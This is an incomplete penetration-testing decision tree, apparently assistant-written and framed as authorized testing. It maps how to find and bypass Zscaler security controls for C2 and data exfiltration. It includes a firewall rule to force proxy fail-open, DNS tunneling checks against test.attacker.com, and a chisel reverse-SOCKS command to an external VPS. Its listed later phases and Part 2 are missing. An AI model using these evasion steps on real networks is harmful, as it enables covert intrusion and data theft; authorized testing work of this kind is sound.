# Zscaler Penetration Testing Decision Tree & Client Connector Reverse Engineering Guide

> **Classification:** Authorized Testing Reference  
> **Version:** 1.0 — March 2026  
> **Author:** Hex 🔮 for Scott  
> **Purpose:** Systematic coverage of all Zscaler attack surfaces for authorized penetration tests  

---

## Table of Contents

- [PART 1: Zscaler Pentest Decision Tree](#part-1-zscaler-pentest-decision-tree)
  - [Phase 0: Pre-Engagement Intelligence](#phase-0-pre-engagement-intelligence)
  - [Phase 1: Reconnaissance](#phase-1-reconnaissance-decision-tree)
  - [Phase 2: ZIA Bypass](#phase-2-zia-bypass-decision-tree)
  - [Phase 3: ZPA Bypass](#phase-3-zpa-bypass-decision-tree)
  - [Phase 4: Authentication Attacks](#phase-4-authentication-attack-decision-tree)
  - [Phase 5: C2 Establishment](#phase-5-c2-establishment-decision-tree)
  - [Phase 6: Data Exfiltration](#phase-6-data-exfiltration-decision-tree)
  - [Phase 7: Client-Side Attacks](#phase-7-client-side-attack-decision-tree)
  - [Phase 8: Post-Exploitation](#phase-8-post-exploitation-decision-tree)
- [PART 2: Client Connector Internals & Reverse Engineering](#part-2-zscaler-client-connector-internals--reverse-engineering)
  - [Windows Client Connector](#windows-client-connector)
  - [macOS Client Connector](#macos-client-connector)
  - [Linux Client Connector](#linux-client-connector)
  - [Reverse Engineering Methodology](#reverse-engineering-methodology)
  - [Known CVEs and Historical Vulnerabilities](#known-cves-and-historical-vulnerabilities)
  - [Persistence and Backdoor Opportunities](#persistence-and-backdoor-opportunities)

---

# PART 1: Zscaler Pentest Decision Tree

## Technique ID Reference

| Prefix     | Category                        |
|------------|---------------------------------|
| `RECON-`   | Reconnaissance                  |
| `ZIA-SSL-` | ZIA SSL inspection bypass       |
| `ZIA-PAC-` | ZIA PAC file bypass             |
| `ZIA-PROTO-`| ZIA Protocol bypass            |
| `ZIA-CC-`  | ZIA Client Connector bypass     |
| `ZIA-CAT-` | ZIA Category/URL bypass         |
| `ZIA-DLP-` | ZIA DLP bypass                  |
| `ZPA-`     | ZPA bypass                      |
| `AUTH-`    | Authentication attacks          |
| `C2-`      | C2 establishment                |
| `EXFIL-`   | Data exfiltration               |
| `CLIENT-`  | Client-side attacks             |
| `POST-`    | Post-exploitation               |

## Detection Risk Legend

| Rating   | Meaning                                                  |
|----------|----------------------------------------------------------|
| **LOW**  | Passive/normal traffic, unlikely to trigger alerts       |
| **MEDIUM** | May generate logs, could be noticed during review      |
| **HIGH** | Active exploitation, likely triggers real-time alerts     |

---

## Phase 0: Pre-Engagement Intelligence

Gather this information before testing begins. Every branch in the decision tree depends on these inputs.

```
PHASE 0: PRE-ENGAGEMENT CHECKLIST
══════════════════════════════════════════════════════════════════
│
├── [P0-01] What Zscaler products are deployed?
│   ├── ZIA (Zscaler Internet Access) — web/cloud security gateway
│   ├── ZPA (Zscaler Private Access) — zero-trust app access
│   ├── ZDX (Zscaler Digital Experience) — monitoring/telemetry
│   └── ZCC (Zscaler Client Connector) — endpoint agent
│
├── [P0-02] Client Connector version?
│   ├── Determine exact version: Settings → About
│   ├── Windows: reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v version
│   ├── macOS: defaults read /Applications/Zscaler/Zscaler.app/Contents/Info.plist CFBundleShortVersionString
│   └── Linux: zscaler-cli --version or dpkg -l | grep zscaler
│
├── [P0-03] SSL inspection configuration?
│   ├── Fully enabled (all traffic)?
│   ├── Partially enabled (some categories/domains bypassed)?
│   ├── Disabled?
│   └── Which CA cert is used? (Zscaler default or custom org CA?)
│
├── [P0-04] Whitelisted/bypassed categories or domains?
│   ├── Financial/banking sites?
│   ├── Healthcare sites?
│   ├── Government sites?
│   ├── Certificate pinned applications?
│   └── Custom bypass list?
│
├── [P0-05] PAC file details?
│   ├── Is a PAC file in use?
│   ├── Where is it hosted? (Zscaler cloud, internal server, GPO?)
│   ├── Can you retrieve it?
│   └── What forwarding profile is applied?
│
├── [P0-06] Identity Provider (IdP) integration?
│   ├── Azure AD / Entra ID
│   ├── Okta
│   ├── Ping Identity
│   ├── ADFS
│   ├── OneLogin
│   └── Custom SAML/OIDC
│
├── [P0-07] Target platforms?
│   ├── Windows (which versions?)
│   ├── macOS (which versions?)
│   ├── Linux (which distros?)
│   ├── iOS
│   └── Android
│
├── [P0-08] Tester access level?
│   ├── Standard domain user with endpoint access
│   ├── Local admin on endpoint
│   ├── No endpoint access (external perspective only)
│   └── Zscaler admin portal access (for config review)
│
├── [P0-09] Controlled infrastructure?
│   ├── Controlled domain name?
│   ├── External VPS/server?
│   ├── DNS infrastructure?
│   └── Cloud service accounts (AWS/Azure/GCP)?
│
├── [P0-10] Tunnel mode?
│   ├── Z-Tunnel 1.0 (proxy-based, HTTP/HTTPS only)
│   ├── Z-Tunnel 2.0 (packet-level, all ports/protocols)
│   └── Z-Tunnel with local proxy (hybrid mode)
│
└── [P0-11] Traffic forwarding method?
    ├── Client Connector (ZCC)
    ├── PAC file (browser proxy)
    ├── GRE tunnel (site-to-site)
    ├── IPSec tunnel (site-to-site)
    └── Proxy chaining (upstream proxy → Zscaler)
```

### Enumeration Commands — Pre-Engagement

```powershell
# Windows: Identify Zscaler installation and version
reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" 2>$null
reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler\ZPA" 2>$null
Get-ItemProperty "HKLM:\SOFTWARE\Zscaler Inc.\Zscaler" -ErrorAction SilentlyContinue

# Windows: Identify Zscaler services
Get-Service | Where-Object { $_.DisplayName -like "*Zscaler*" -or $_.Name -like "*ZSA*" }
sc.exe query ZSAService
sc.exe query ZSATunnel
sc.exe query ZSAUpdater

# Windows: Identify PAC file in use
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings" /v AutoConfigURL
netsh winhttp show proxy

# Windows: Check Zscaler certificate in trust store
Get-ChildItem -Path Cert:\LocalMachine\Root | Where-Object { $_.Subject -like "*Zscaler*" }

# macOS: Identify Zscaler
ls -la /Applications/Zscaler/
launchctl list | grep -i zscaler
security find-certificate -a -c "Zscaler" /Library/Keychains/System.keychain

# Linux: Identify Zscaler
systemctl list-units | grep -i zscaler
dpkg -l | grep -i zscaler
rpm -qa | grep -i zscaler
ls -la /opt/zscaler/
```

---

## Phase 1: Reconnaissance Decision Tree

```
PHASE 1: RECONNAISSANCE
══════════════════════════════════════════════════════════════════

START
│
├─[RECON-01] Can you retrieve the PAC file? [LOW]
│  │  Prereq: Network access
│  │  Try: Browser proxy settings, WPAD, GPO, netsh winhttp show proxy
│  │
│  ├── YES
│  │   ├── Analyze PAC file for bypass conditions
│  │   │   ├── Does it contain DIRECT return paths?
│  │   │   │   ├── YES → Document bypassed destinations [RECON-01a] ✅ SUCCESS
│  │   │   │   └── NO → Continue analysis
│  │   │   ├── Does it contain internal IP/subnet exclusions?
│  │   │   │   ├── YES → Map excluded subnets → [Branch to ZIA-PAC-*] ✅ SUCCESS
│  │   │   │   └── NO → Continue
│  │   │   ├── Does it contain hostname-based exceptions?
│  │   │   │   ├── YES → Document exception patterns → Can you match them? ✅ SUCCESS
│  │   │   │   └── NO → Continue
│  │   │   ├── Does it reference specific Zscaler enforcement nodes?
│  │   │   │   ├── YES → Map Zscaler cloud instance [RECON-01b] ✅ SUCCESS
│  │   │   │   └── NO → Continue
│  │   │   └── Does it fall back to DIRECT on error/timeout?
│  │   │       ├── YES → PAC failopen is exploitable → [ZIA-PAC-03] ✅ SUCCESS
│  │   │       └── NO → PAC is resilient → document finding
│  │   │
│  │   └── ► Continue to RECON-02
│  │
│  └── NO
│      ├── Is Client Connector installed?
│      │   ├── YES → PAC may be embedded in ZCC config → [Branch to CLIENT-*]
│      │   └── NO → How is traffic forwarded?
│      │       ├── GRE tunnel → [RECON-06]
│      │       ├── IPSec tunnel → [RECON-06]
│      │       ├── Proxy chaining → [RECON-07]
│      │       └── Unknown → Run traffic analysis → [RECON-05]
│      └── ► Continue to RECON-02
│
├─[RECON-02] Can you identify the Zscaler cloud instance? [LOW]
│  │  Prereq: Network access, DNS resolution
│  │  Try: nslookup gateway.<org>.zscaler.net
│  │       curl -sI https://gateway.<org>.zscalerone.net
│  │       Check certificate CNs for *.zscaler.net, *.zscalerone.net, *.zscalertwo.net, *.zscalerthree.net, *.zscloud.net
│  │
│  ├── YES
│  │   ├── Identify Zscaler cloud: zscaler.net, zscalerone.net, zscalertwo.net, zscalerthree.net, zscloud.net
│  │   ├── Map enforcement nodes (ZENs)
│  │   │   └── nslookup <org>.zscaler.net → Returns nearest ZEN IPs
│  │   ├── Identify admin portal URL
│  │   │   └── https://admin.<cloud>.net (e.g., admin.zscalerone.net)
│  │   ├── Identify mobile/SAML portal
│  │   │   └── https://mobile.<cloud>.net/<org>
│  │   ├── Map PAC file URL
│  │   │   └── http://pac.<cloud>.net/<org>/proxy.pac
│  │   └── ✅ SUCCESS → Document cloud instance, ZEN IPs, admin URL
│  │
│  └── NO
│      ├── Try DNS-based fingerprinting
│      │   ├── dig +short _zscaler._tcp.<domain> SRV
│      │   ├── Check corporate DNS for zscaler-related entries
│      │   └── Inspect TLS certificates on port 443 for Zscaler Subject/Issuer
│      ├── Try traffic analysis
│      │   ├── Capture outbound traffic → Look for connections to 165.225.0.0/16, 104.129.192.0/20
│      │   └── Check HTTP headers for X-Zscaler-* headers
│      ├── Found instance?
│      │   ├── YES → ✅ SUCCESS → Back to mapping above
│      │   └── NO → ⛔ BLOCKED → Cannot identify cloud; proceed with other recon
│      └── ► Continue to RECON-03
│
├─[RECON-03] Zscaler certificate analysis [LOW]
│  │  Prereq: HTTPS connection through Zscaler
│  │
│  ├── Is SSL inspection active?
│  │   ├── Visit https://ip.zscaler.com → Shows Zscaler enforcement info
│  │   ├── Check cert issuer on HTTPS connections
│  │   │   └── openssl s_client -connect example.com:443 2>/dev/null | openssl x509 -noout -issuer
│  │   ├── Issuer contains "Zscaler" or org-specific intermediate CA?
│  │   │   ├── YES → SSL inspection is ACTIVE ✅ SUCCESS → Document CA chain
│  │   │   │   ├── Extract Zscaler root CA
│  │   │   │   │   └── openssl s_client -connect example.com:443 -showcerts 2>/dev/null
│  │   │   │   ├── Check if same CA is used for all domains
│  │   │   │   └── Test category-specific bypass domains (see ZIA-SSL-*)
│  │   │   └── NO → SSL inspection may be DISABLED or BYPASSED for this destination
│  │   │       ├── Test multiple domains across categories
│  │   │       └── Document which categories are inspected vs bypassed
│  │   └── ip.zscaler.com shows "Not using Zscaler"?
│  │       ├── Traffic may be bypassing Zscaler entirely
│  │       └── Check routing/PAC to understand why
│  │
│  └── ► Continue to RECON-04
│
├─[RECON-04] Enumerate Zscaler forwarding profile [LOW]
│  │  Prereq: Endpoint access
│  │
│  ├── Windows: Check registry for forwarding profile
│  │   └── reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v ForwardingProfile
│  ├── Check ZCC UI → More → Forwarding Profile
│  ├── Check ZCC logs for forwarding decisions
│  │   └── type C:\ProgramData\Zscaler\ZSAService_*.log | findstr "forwarding"
│  ├── Identify tunnel mode (Z-Tunnel 1.0 vs 2.0)
│  │   ├── Z-Tunnel 1.0 → Only HTTP/HTTPS proxied → Non-web protocols bypass ✅ SUCCESS
│  │   └── Z-Tunnel 2.0 → All traffic tunneled → Need protocol-level bypass
│  │
│  └── ► Continue to RECON-05
│
├─[RECON-05] Network traffic analysis [LOW]
│  │  Prereq: Packet capture capability
│  │
│  ├── Capture baseline traffic
│  │   ├── Wireshark/tcpdump: Identify Zscaler ZEN connections
│  │   ├── Map all destination IPs/ports used by ZCC
│  │   ├── Identify non-Zscaler traffic (bypassed)
│  │   └── Document tunnel encapsulation method
│  ├── Identify trusted network detection
│  │   ├── Is ZCC behavior different on corporate network vs off-network?
│  │   ├── What triggers "trusted network" mode?
│  │   │   ├── DNS-based detection (resolves specific internal hostname)
│  │   │   ├── DHCP option-based detection
│  │   │   └── Network adapter/SSID-based detection
│  │   └── Can trusted network conditions be spoofed? → [ZIA-CC-05]
│  │
│  └── ► Continue to RECON-06
│
├─[RECON-06] GRE/IPSec tunnel analysis [MEDIUM]
│  │  Prereq: Network infrastructure access or packet captures
│  │
│  ├── Is traffic forwarded via GRE tunnel?
│  │   ├── YES → Identify GRE endpoints
│  │   │   ├── Can you route traffic around the GRE tunnel? ✅ SUCCESS
│  │   │   ├── Is GRE tunnel authenticated? (usually not)
│  │   │   └── Can you inject into the GRE tunnel? [MEDIUM]
│  │   └── NO → Check IPSec
│  ├── Is traffic forwarded via IPSec tunnel?
│  │   ├── YES → Identify IPSec endpoints and config
│  │   │   ├── IKEv1 or IKEv2?
│  │   │   ├── Pre-shared key or certificate?
│  │   │   └── Can you route around the tunnel? ✅ SUCCESS
│  │   └── NO → Continue
│  │
│  └── ► Continue to RECON-07
│
└─[RECON-07] Proxy chain analysis [LOW]
   │  Prereq: Proxy configuration access
   │
   ├── Is an upstream proxy chaining to Zscaler?
   │   ├── YES → Identify the chain: Client → Local proxy → Zscaler
   │   │   ├── Can you bypass the local proxy? ✅ SUCCESS
   │   │   ├── Does the local proxy add authentication headers?
   │   │   └── Can you connect directly to Zscaler, bypassing local proxy?
   │   └── NO → Traffic goes directly to Zscaler or via ZCC
   │
   └── PHASE 1 COMPLETE → Proceed to Phase 2
```

---

## Phase 2: ZIA Bypass Decision Tree

### 2.1 SSL Inspection Bypass

```
PHASE 2.1: SSL INSPECTION BYPASS
══════════════════════════════════════════════════════════════════

START → Is SSL inspection confirmed active? (from RECON-03)
│
├── NO → SSL inspection is disabled
│   └── All HTTPS traffic is opaque to Zscaler → ✅ SUCCESS (ZIA-SSL-00)
│       └── Use any HTTPS C2/exfil → Zscaler cannot inspect content
│
├── YES → SSL inspection is active. Test bypass paths:
│
├─[ZIA-SSL-01] Test SSL inspection bypass via certificate pinning [LOW]
│  │  Prereq: Control of client application
│  │  Method: Use application with certificate pinning that refuses Zscaler MITM cert
│  │
│  ├── Does the pinned application connect successfully?
│  │   ├── YES → Zscaler is not inspecting pinned apps ✅ SUCCESS
│  │   │   └── C2/exfil via pinned application channel
│  │   └── NO → Connection blocked entirely
│  │       ├── Application fails closed (refuses Zscaler cert) → BLOCKED
│  │       └── ► Try ZIA-SSL-02
│  │
├─[ZIA-SSL-02] Test SSL inspection bypass via bypassed categories [LOW]
│  │  Prereq: Knowledge of bypassed categories (from P0-04)
│  │  Method: Host C2/exfil on domain in bypassed category
│  │
│  │  Common bypassed categories:
│  │  ├── Financial/banking
│  │  ├── Healthcare
│  │  ├── Government
│  │  ├── Education (.edu)
│  │  └── Custom org-specific bypasses
│  │
│  ├── Can you register/use a domain in a bypassed category?
│  │   ├── YES → Set up HTTPS listener → Test if inspection is bypassed
│  │   │   ├── Cert issuer is NOT Zscaler → ✅ SUCCESS — uninspected channel
│  │   │   └── Cert issuer IS Zscaler → Category bypass doesn't apply here → BLOCKED
│  │   └── NO → ► Try ZIA-SSL-03
│  │
├─[ZIA-SSL-03] Test SSL inspection bypass via TLS 1.3 ESNI/ECH [LOW]
│  │  Prereq: Server supporting ECH (Encrypted Client Hello)
│  │  Method: TLS with ECH hides SNI from Zscaler
│  │
│  ├── Does Zscaler support/intercept ECH?
│  │   ├── YES → Zscaler decrypts ECH → BLOCKED
│  │   └── NO → ECH traffic passes uninspected or is blocked
│  │       ├── Passes through → ✅ SUCCESS — Zscaler can't see SNI
│  │       └── Blocked entirely → ⛔ BLOCKED → ► Try ZIA-SSL-04
│  │
├─[ZIA-SSL-04] Test SSL inspection bypass via QUIC/HTTP3 [LOW]
│  │  Prereq: QUIC-capable client and server
│  │  Method: QUIC uses UDP:443, may bypass HTTP proxy inspection
│  │
│  ├── Is QUIC/UDP:443 blocked?
│  │   ├── YES → ⛔ BLOCKED → ► Try ZIA-SSL-05
│  │   └── NO → Does QUIC traffic bypass SSL inspection?
│  │       ├── YES → ✅ SUCCESS — uninspected channel via QUIC
│  │       └── NO → Zscaler handles QUIC → ⛔ BLOCKED
│  │
├─[ZIA-SSL-05] Test SSL inspection bypass via IP-literal connections [LOW]
│  │  Prereq: Direct IP access to C2 server
│  │  Method: Connect to IP directly, no SNI
│  │
│  ├── Does Zscaler inspect connections to raw IPs?
│  │   ├── YES → Inspected → ⛔ BLOCKED
│  │   └── NO → ✅ SUCCESS — IP-based connections bypass SNI-based rules
│  │
├─[ZIA-SSL-06] Test SSL inspection bypass via non-standard ports [LOW]
│  │  Prereq: Controlled server on non-standard HTTPS port
│  │  Method: HTTPS on port 8443, 4443, 10443, etc.
│  │
│  ├── Z-Tunnel 1.0 in use?
│  │   ├── YES → Only ports 80/443 proxied → Non-standard ports bypass ✅ SUCCESS
│  │   └── NO (Z-Tunnel 2.0) → All ports tunneled
│  │       ├── Does Zscaler inspect HTTPS on non-standard ports?
│  │       │   ├── YES → ⛔ BLOCKED
│  │       │   └── NO → ✅ SUCCESS
│  │
├─[ZIA-SSL-07] Test SSL inspection bypass via client certificate auth [MEDIUM]
│  │  Prereq: Controlled server requiring mTLS
│  │  Method: mTLS may cause Zscaler inspection to fail/bypass
│  │
│  ├── Does mTLS connection succeed through Zscaler?
│  │   ├── YES with inspection → Zscaler proxies mTLS → ⛔ BLOCKED
│  │   ├── YES without inspection → ✅ SUCCESS — mTLS bypasses inspection
│  │   └── NO (connection fails) → ⛔ BLOCKED — Zscaler breaks mTLS
│  │
├─[ZIA-SSL-08] Test SSL inspection bypass via custom protocol over TLS [MEDIUM]
│  │  Prereq: Custom application
│  │  Method: Non-HTTP protocol wrapped in TLS (e.g., custom binary protocol over TLS on 443)
│  │
│  ├── Does Zscaler attempt to inspect non-HTTP over TLS?
│  │   ├── YES → Inspection may fail, connection may break → behavior varies
│  │   └── NO → ✅ SUCCESS — custom protocol passes uninspected
│  │
├─[ZIA-SSL-09] Test SSL inspection bypass via IPv6 [LOW]
│  │  Prereq: IPv6 connectivity
│  │  Method: Zscaler has historically had limited IPv6 support
│  │
│  ├── Is IPv6 traffic routed through Zscaler?
│  │   ├── YES → Inspected same as IPv4 → ⛔ BLOCKED
│  │   └── NO → ✅ SUCCESS — IPv6 traffic bypasses Zscaler entirely
│  │       └── Establish IPv6-only C2 channel
│  │
└─[ZIA-SSL-10] Test SSL inspection bypass via WebSocket upgrade [LOW]
   │  Prereq: WebSocket-capable C2 server
   │  Method: Initial HTTPS → WebSocket upgrade → persistent bidirectional channel
   │
   ├── Does Zscaler inspect WebSocket frames after upgrade?
   │   ├── YES → Content visible → ⛔ BLOCKED (for content hiding)
   │   └── NO → ✅ SUCCESS — WebSocket frames pass uninspected post-upgrade
   │
   └── ALL ZIA-SSL-* BLOCKED? → Proceed to ZIA-PAC bypass paths
```

### 2.2 PAC File Bypass

```
PHASE 2.2: PAC FILE BYPASS
══════════════════════════════════════════════════════════════════

START → Is traffic forwarded via PAC file? (from RECON-01)
│
├── NO → PAC is not in use → Skip to ZIA-PROTO-*
│
├── YES → PAC file is directing traffic to Zscaler
│
├─[ZIA-PAC-01] PAC file DIRECT exceptions [LOW]
│  │  Prereq: Retrieved PAC file content
│  │  Method: Identify domains/IPs that return DIRECT
│  │
│  ├── Are there DIRECT return paths in the PAC?
│  │   ├── YES
│  │   │   ├── Internal subnets (10.x, 172.16.x, 192.168.x) → Expected
│  │   │   ├── Specific external domains → ✅ SUCCESS — traffic to these bypasses Zscaler
│  │   │   │   └── Can you tunnel C2 through a bypassed domain? (DNS CNAME, CDN, etc.)
│  │   │   └── Wildcard patterns → Map full scope of bypass ✅ SUCCESS
│  │   └── NO → All traffic goes to PROXY → ► Try ZIA-PAC-02
│  │
├─[ZIA-PAC-02] PAC file modification [MEDIUM]
│  │  Prereq: Write access to PAC file location
│  │  Method: Modify PAC to return DIRECT for attacker-controlled destinations
│  │
│  ├── Is PAC file hosted locally?
│  │   ├── YES → Can you modify it?
│  │   │   ├── YES → Add DIRECT return for C2 domain ✅ SUCCESS [HIGH detection]
│  │   │   └── NO → File permissions prevent modification → ⛔ BLOCKED
│  │   └── NO → PAC hosted on remote server
│  │       ├── Can you compromise the PAC hosting server? [HIGH]
│  │       │   ├── YES → ✅ SUCCESS — modify PAC at source
│  │       │   └── NO → ⛔ BLOCKED
│  │       └── Can you MITM the PAC download? (HTTP, not HTTPS?)
│  │           ├── PAC served over HTTP → MITM possible ✅ SUCCESS [HIGH]
│  │           └── PAC served over HTTPS → ⛔ BLOCKED
│  │
├─[ZIA-PAC-03] PAC file failopen exploitation [LOW]
│  │  Prereq: PAC file with error handling
│  │  Method: Cause PAC file to fail, triggering DIRECT fallback
│  │
│  ├── Does PAC file return DIRECT on error?
│  │   ├── YES
│  │   │   ├── Block access to Zscaler proxy IPs (local firewall rule)
│  │   │   │   ├── netsh advfirewall firewall add rule name="Block Zscaler" dir=out action=block remoteip=<ZEN_IPs>
│  │   │   │   └── Traffic falls back to DIRECT → ✅ SUCCESS [MEDIUM]
│  │   │   ├── Corrupt DNS resolution for PAC-referenced proxies
│  │   │   └── Overload local proxy causing timeouts
│  │   └── NO → PAC fails closed → ⛔ BLOCKED
│  │
├─[ZIA-PAC-04] Browser proxy override [MEDIUM]
│  │  Prereq: Can modify browser proxy settings
│  │  Method: Override PAC with direct/custom proxy
│  │
│  ├── Are browser proxy settings locked by GPO?
│  │   ├── YES → Can you bypass GPO? (local admin required)
│  │   │   ├── YES → Set proxy to direct → ✅ SUCCESS [HIGH]
│  │   │   └── NO → ⛔ BLOCKED
│  │   └── NO → Change proxy settings → ✅ SUCCESS [MEDIUM]
│  │       └── But: ZCC may override browser settings if installed
│  │
├─[ZIA-PAC-05] WPAD hijacking [HIGH]
│  │  Prereq: WPAD enabled in environment, network access
│  │  Method: Serve malicious PAC via WPAD
│  │
│  ├── Is WPAD enabled?
│  │   ├── YES
│  │   │   ├── Can you register wpad.<domain> in DNS? → ✅ SUCCESS [HIGH]
│  │   │   ├── Can you respond to WPAD DHCP option 252? → ✅ SUCCESS [HIGH]
│  │   │   └── Can you respond via LLMNR/NBT-NS for WPAD? → ✅ SUCCESS [HIGH]
│  │   └── NO → ⛔ BLOCKED
│  │
└─[ZIA-PAC-06] PAC file race condition [MEDIUM]
   │  Prereq: PAC file periodic refresh
   │  Method: Serve malicious PAC during refresh window
   │
   ├── When does the browser/OS refresh the PAC?
   │   ├── On network change → Trigger network change
   │   ├── On timer (30 min, 1 hr, etc.) → Wait for refresh
   │   └── Can you force a PAC refresh? → ✅ SUCCESS if timed correctly
   │
   └── ALL ZIA-PAC-* BLOCKED? → Proceed to ZIA-PROTO-*
```

### 2.3 Protocol Bypass

```
PHASE 2.3: PROTOCOL BYPASS
══════════════════════════════════════════════════════════════════

START → What tunnel mode is in use? (from RECON-04)
│
├── Z-Tunnel 1.0 (HTTP/HTTPS only)
│   └── All non-HTTP/S protocols bypass Zscaler by default
│       ├── DNS (UDP/53) → Likely not inspected → [ZIA-PROTO-01]
│       ├── SSH (TCP/22) → Not proxied → [ZIA-PROTO-06]
│       ├── ICMP → Not proxied → [ZIA-PROTO-03]
│       ├── RDP (TCP/3389) → Not proxied → Direct access possible
│       └── Any custom protocol → Not proxied ✅ SUCCESS
│
├── Z-Tunnel 2.0 (all traffic)
│   └── All protocols tunneled → Need protocol-level bypass
│
├─[ZIA-PROTO-01] DNS tunneling [LOW→MEDIUM]
│  │  Prereq: Controlled DNS server, DNS resolves outside Zscaler
│  │  Tools: iodine, dnscat2, dns2tcp, cobaltstrike DNS beacon
│  │
│  ├── Does DNS resolve through Zscaler?
│  │   ├── YES → Zscaler inspects DNS
│  │   │   ├── Is DNS tunneling detection enabled?
│  │   │   │   ├── YES → Use low-and-slow DNS queries
│  │   │   │   │   ├── TXT records with small payloads → Detected? 
│  │   │   │   │   │   ├── YES → ⛔ BLOCKED → ► Try CNAME encoding
│  │   │   │   │   │   └── NO → ✅ SUCCESS [MEDIUM]
│  │   │   │   │   ├── CNAME records → Detected?
│  │   │   │   │   │   ├── YES → ⛔ BLOCKED → ► Try ZIA-PROTO-02
│  │   │   │   │   │   └── NO → ✅ SUCCESS [MEDIUM]
│  │   │   │   │   └── A/AAAA records with encoded subdomains → Detected?
│  │   │   │   │       ├── YES → ⛔ BLOCKED
│  │   │   │   │       └── NO → ✅ SUCCESS [MEDIUM]
│  │   │   │   └── NO → DNS tunnel freely → ✅ SUCCESS [LOW]
│  │   │   └── Note: Zscaler DNS security may block known tunnel signatures
│  │   └── NO → DNS resolves directly (not through Zscaler)
│  │       └── DNS tunnel is completely uninspected → ✅ SUCCESS [LOW]
│  │
│  │  # Test DNS resolution path:
│  │  nslookup test.attacker.com
│  │  dig @8.8.8.8 test.attacker.com  # Does this bypass?
│  │  # Test if DoH bypasses:
│  │  curl https://dns.google/resolve?name=test.attacker.com
│  │
├─[ZIA-PROTO-02] DNS over HTTPS (DoH) tunneling [LOW]
│  │  Prereq: DoH-capable client, DoH resolver accessible
│  │  Method: Encapsulate DNS queries in HTTPS to bypass DNS inspection
│  │
│  ├── Is DoH blocked by Zscaler?
│  │   ├── YES → Known DoH resolvers blocked (dns.google, 1.1.1.1, etc.)
│  │   │   ├── Custom DoH resolver on controlled domain?
│  │   │   │   ├── YES → ✅ SUCCESS — custom DoH endpoint bypasses DNS inspection
│  │   │   │   └── NO → ⛔ BLOCKED → ► Try ZIA-PROTO-03
│  │   └── NO → DoH resolves freely → ✅ SUCCESS
│  │       └── Use DoH for C2 DNS resolution, combine with DNS tunnel
│  │
├─[ZIA-PROTO-03] ICMP tunneling [MEDIUM]
│  │  Prereq: ICMP not blocked at network edge
│  │  Tools: icmpsh, hans, ptunnel-ng
│  │
│  ├── Can you ping external hosts?
│  │   ├── YES
│  │   │   ├── Is ICMP tunneled through Zscaler (Z-Tunnel 2.0)?
│  │   │   │   ├── YES → Zscaler may inspect ICMP payloads
│  │   │   │   │   ├── Standard ICMP tunnel detected?
│  │   │   │   │   │   ├── YES → ⛔ BLOCKED → ► Try ZIA-PROTO-04
│  │   │   │   │   │   └── NO → ✅ SUCCESS [MEDIUM]
│  │   │   │   └── NO → ICMP bypasses Zscaler → ✅ SUCCESS [LOW]
│  │   │   └── Establish ICMP tunnel
│  │   │       └── icmpsh: attacker runs listener, victim runs client
│  │   └── NO → ICMP blocked → ⛔ BLOCKED → ► Try ZIA-PROTO-04
│  │
├─[ZIA-PROTO-04] WebSocket tunneling [LOW]
│  │  Prereq: WebSocket-capable C2 and controlled server
│  │  Tools: wstunnel, chisel, ligolo
│  │
│  ├── Can you establish WebSocket connections?
│  │   ├── YES
│  │   │   ├── Does Zscaler inspect WebSocket content?
│  │   │   │   ├── YES → Payload visible → Use encryption within WS
│  │   │   │   │   ├── Encrypted WS payload detected?
│  │   │   │   │   │   ├── YES → ⛔ BLOCKED
│  │   │   │   │   │   └── NO → ✅ SUCCESS [LOW]
│  │   │   │   └── NO → ✅ SUCCESS [LOW]
│  │   │   └── Use WSS (WebSocket over TLS) on port 443
│  │   │       └── Blends with normal HTTPS traffic
│  │   └── NO → WebSocket blocked → ⛔ BLOCKED → ► Try ZIA-PROTO-05
│  │
├─[ZIA-PROTO-05] SSH tunneling / SOCKS proxy [MEDIUM]
│  │  Prereq: SSH access to external server
│  │
│  ├── Is outbound SSH (TCP/22) allowed?
│  │   ├── YES
│  │   │   ├── SSH tunnel: ssh -D 1080 user@external-server
│  │   │   ├── SSH over HTTPS (port 443): sslh on server, SSH on 443
│  │   │   └── ✅ SUCCESS [MEDIUM]
│  │   └── NO → SSH blocked
│  │       ├── SSH over port 443? → [ZIA-PROTO-06]
│  │       └── SSH over HTTP CONNECT? → ⛔ Likely BLOCKED
│  │
├─[ZIA-PROTO-06] Tunneling over allowed protocols [MEDIUM]
│  │  Prereq: Identified allowed outbound protocols
│  │  Tools: chisel, ligolo-ng, reGeorg, Neo-reGeorg, pivotnacci
│  │
│  ├── HTTP/S allowed → Use HTTP tunnel (chisel, ligolo-ng)
│  │   ├── chisel server on VPS, chisel client from endpoint
│  │   │   └── chisel client https://vps:443 R:socks
│  │   └── ✅ SUCCESS [MEDIUM]
│  ├── DNS allowed → dnscat2, iodine (see ZIA-PROTO-01)
│  ├── ICMP allowed → ptunnel-ng (see ZIA-PROTO-03)
│  └── Nothing allowed → ⛔ BLOCKED → Try cloud service tunnels (ZIA-PROTO-07)
│  │
├─[ZIA-PROTO-07] Cloud service tunnel bypass [LOW]
│  │  Prereq: Access to cloud service (Azure, AWS, GCP)
│  │  Method: Use allowed cloud service as tunnel intermediary
│  │
│  ├── Are cloud service endpoints (*.amazonaws.com, *.azure.com, *.googleapis.com) allowed?
│  │   ├── YES
│  │   │   ├── AWS: Lambda function relay → ✅ SUCCESS [LOW]
│  │   │   ├── Azure: Function App relay → ✅ SUCCESS [LOW]
│  │   │   ├── GCP: Cloud Function relay → ✅ SUCCESS [LOW]
│  │   │   ├── Cloudflare Workers → ✅ SUCCESS [LOW]
│  │   │   └── GitHub/GitLab API as C2 channel → ✅ SUCCESS [LOW]
│  │   └── NO → Cloud services blocked → Unusual, verify → ⛔ BLOCKED
│  │
├─[ZIA-PROTO-08] Protocol smuggling [MEDIUM]
│  │  Prereq: Creative protocol manipulation
│  │  Method: Embed protocols within allowed protocol structures
│  │
│  ├── HTTP request smuggling (CL/TE desync)
│  │   ├── Does Zscaler proxy normalize HTTP requests?
│  │   │   ├── YES → Smuggling may fail → ⛔ BLOCKED
│  │   │   └── NO → ✅ SUCCESS — smuggle requests past inspection [HIGH]
│  ├── HTTP/2 stream multiplexing
│  │   ├── Does Zscaler inspect all HTTP/2 streams?
│  │   │   ├── YES → ⛔ BLOCKED
│  │   │   └── NO → ✅ SUCCESS
│  └── gRPC over HTTP/2
│      └── Does Zscaler inspect gRPC payloads?
│          ├── YES → ⛔ BLOCKED
